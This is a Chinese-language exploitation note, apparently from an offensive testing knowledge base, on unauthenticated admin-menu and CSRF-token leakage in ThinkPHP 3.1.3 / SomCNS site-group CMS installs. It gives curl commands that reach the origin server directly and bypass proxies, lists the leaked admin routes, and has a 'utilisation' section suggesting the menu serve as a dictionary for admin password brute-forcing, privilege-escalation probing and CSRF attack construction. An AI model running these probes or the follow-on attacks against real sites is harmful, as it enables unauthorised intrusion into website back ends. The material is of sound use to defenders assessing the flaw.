# ThinkPHP 3.1.3 / SomCNS 站群后台 Public 控制器零鉴权直出

## 前置条件
- 目标为 ThinkPHP 3.1.3 / SomCNS 站群 CMS（后台路由形如 `/Admin/<Controller>/<action>`，页面含 `__hash__` 隐藏域）。
- 能直连源站；本机挂代理 / fake-ip 时必须 `--noproxy '*'`，建议 `--resolve <域名>:443:<源站IP>` 钉住源站，避免代理页造成假 200。
- 无需账号、Cookie、Token。

## 复现

```bash
T=<TARGET>; IP=<ORIGIN_IP>

# 1) 后台左侧菜单（零鉴权）
curl -sk --noproxy '*' --resolve $T:443:$IP "https://$T/Admin/Public/left" -D -

# 2) 后台头部（含 __hash__ 令牌）
curl -sk --noproxy '*' --resolve $T:443:$IP "https://$T/Admin/Public/top" -D -

# 3) 参数扰动对照（菜单不变 = 静态模板）
curl -sk --noproxy '*' --resolve $T:443:$IP "https://$T/Admin/Public/left?tpl=x&id=1&m=a&uid=1" | grep -c '<a href='
```

## 判据

1. `/Admin/Public/left` → `HTTP 200`（实测约 2542B），正文为后台左侧菜单 HTML，含：
   - `<a href="/admin/member/listMember.html?l=zh-cn" >会员管理</a>`
   - `<a href="/admin/shop/orderAll/type/tab/1.html?l=zh-cn" >购物</a>`
2. `/Admin/Public/top` → `HTTP 200`（实测约 3125B），含：
   - `/admin/public/cpanel.html`（系统主页）
   - `/admin/index/logout.html`（退出系统）
   - `<input type="hidden" name="__hash__" value="<32hex>_<32hex>" />`
3. 带 `?tpl=x&id=1&m=a&uid=1` 时菜单条目数量与无参一致 ⇒ 静态模板渲染，非数据驱动。
4. 阴性对照：`/Admin/Public/__nope__` 应返回 404/异常页；若返回登录页，说明该部署有统一鉴权闸门。

## 泄露的后台入口（示例，实际以目标返回为准）
```
admin/index/index          admin/article/articleList   admin/sort/sortList
admin/field/productField   admin/member/listMember     admin/shop/orderAll
admin/qrcode/config        admin/update/index          admin/wap/*
admin/public/cpanel        admin/index/logout
```

## 利用方式
- 把菜单展开成「控制器/方法/参数」字典，直接用于后台口令爆破、越权 action 探测、CSRF 构造。
- `__hash__` 是 `32hex_32hex` 形态的 CSRF 令牌，可用于生成/校验 CSRF PoC。
- 同族替代路径：`/Admin/Tpl/Admin/Public_left.html` 静态模板直读（本库另有条目）。

## 失败常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 302 跳登录 | 该部署在 before 过滤里强制跳登录，或 Public 控制器被改 |
| 200 但空体、耗时约 20s | 应用层 tarpit 兜底，不是文件不存在 |
| 200 但是代理页 | 未加 `--noproxy '*'` / 未 `--resolve` 钉源站 |
| 404 | 路径后缀或路由形式不同，试 `/Admin/Public/left.html`、`/index.php?g=Admin&m=Public&a=left` |

## 影响与定级
仅泄露后台菜单结构与 CSRF 令牌形态，无数据读写能力，定级 low；但它是后台攻击面的高价值字典来源。